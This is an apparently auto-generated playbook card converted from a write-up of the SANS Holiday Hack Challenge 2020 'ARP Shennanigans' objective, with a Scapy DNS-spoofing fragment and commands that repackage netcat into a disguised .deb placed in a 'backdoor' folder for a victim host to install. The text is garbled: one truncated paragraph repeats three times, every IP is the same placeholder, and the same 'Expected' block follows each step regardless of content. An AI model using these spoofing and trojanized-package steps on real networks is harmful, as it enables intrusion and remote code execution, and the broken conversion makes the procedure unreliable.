---
id: challenge-objective-9-arp-shennanigans-b823d2
name: Objective 9 – ARP Shennanigans
description: Go to the NetWars room on the roof and help Alabaster Snowball get access back to a host using ARP. Retrieve the document at /NORTH_POLE_Land_Use_Board_Meeting_Minutes.txt. Who recused herself from the vote described on the document?
category: forensics
triggers: [objective 9 arp shennanigans, network_forensics, sans holiday hack challenge 2020, objective, arp, shennanigans]
tools: [netcat, python, file, tcpdump]
artifacts: [.txt, .pcap]
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: beta-j-sans-holiday-hack-challenge-2020-ac3e2402d923
source_type: challenge
version: 1.0.0
level: technique
depends_on: [forensics-category-overview]
references: [skill:forensics-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Objective 9 – ARP Shennanigans

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `beta-j-sans-holiday-hack-challenge-2020-ac3e2402d923.json` (`TECH-569DFDECDE47CE2B`)
**Source validation:** `imported`

## When to use

- Objective 9 – ARP Shennanigans
- network_forensics
- SANS Holiday Hack Challenge 2020

## Steps

### 1. PROCEDURE:

Well... judging juist by the sheer amount of hints we get for this objective; I’m guessing it’s going to be a tough one! Let’s start by following the hints. Running tcpdump -nni eth0. We see a number of ARP requests for {target_ip} from {target_ip} (which is the host we need to regain access to). At this point I’m guessing that {target_ip} is a malicious machine and that {target_ip} is trying to reach it to establish some kind of reverse shell. So maybe we can get {target_ip} to believe that we are 10.6.6 Documented artifact: an=None ns=None ar=None |>>>>

**Expected:** ~$ python3 –m http.server 80 ... ~$ dpkg -x netcat-traditional_1.10-41.1ubuntu1_amd64.deb work ... ~$ mkdir work/DEBIAN ... ~$ dpkg-deb --build work/ ... ~$ mv work.deb /home/guest/pub/jfrost/backdoor/suriv_amd64.deb

### 2. PROCEDURE: (command 2)

Well... judging juist by the sheer amount of hints we get for this objective; I’m guessing it’s going to be a tough one! Let’s start by following the hints. Running tcpdump -nni eth0. We see a number of ARP requests for {target_ip} from {target_ip} (which is the host we need to regain access to). At this point I’m guessing that {target_ip} is a malicious machine and that {target_ip} is trying to reach it to establish some kind of reverse shell. So maybe we can get {target_ip} to believe that we are 10.6.6

```python
ipaddr_we_arp_spoofed = "{target_ip}"
eth = Ether(src="02:42:0a:06:00:02", dst="4c:24:57:ab:ed:84")
ip=IP(dst="{target_ip}", src="{target_ip}")
udp=UDP(dport=12773,sport=53)
    dns = DNS(
      id=packet[DNS].id,
      qd=packet[DNS].qd,
      aa=1,
      qr=1,
      ancount=1,
      an=DNSRR(rrname=packet[DNS].qd.qname, ttl=10, rdata=ipaddr)
    )
```

**Expected:** ~$ python3 –m http.server 80 ... ~$ dpkg -x netcat-traditional_1.10-41.1ubuntu1_amd64.deb work ... ~$ mkdir work/DEBIAN ... ~$ dpkg-deb --build work/ ... ~$ mv work.deb /home/guest/pub/jfrost/backdoor/suriv_amd64.deb

### 3. PROCEDURE: (command 3)

Well... judging juist by the sheer amount of hints we get for this objective; I’m guessing it’s going to be a tough one! Let’s start by following the hints. Running tcpdump -nni eth0. We see a number of ARP requests for {target_ip} from {target_ip} (which is the host we need to regain access to). At this point I’m guessing that {target_ip} is a malicious machine and that {target_ip} is trying to reach it to establish some kind of reverse shell. So maybe we can get {target_ip} to believe that we are 10.6.6 Documented artifact: >>>f=rdpcap(“/home/guest/outfile.pcap”) >>>f.summary() >>>f[IP].summary()

**Expected:** ~$ python3 –m http.server 80 ... ~$ dpkg -x netcat-traditional_1.10-41.1ubuntu1_amd64.deb work ... ~$ mkdir work/DEBIAN ... ~$ dpkg-deb --build work/ ... ~$ mv work.deb /home/guest/pub/jfrost/backdoor/suriv_amd64.deb

## Placeholders to review

`DNSRR`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
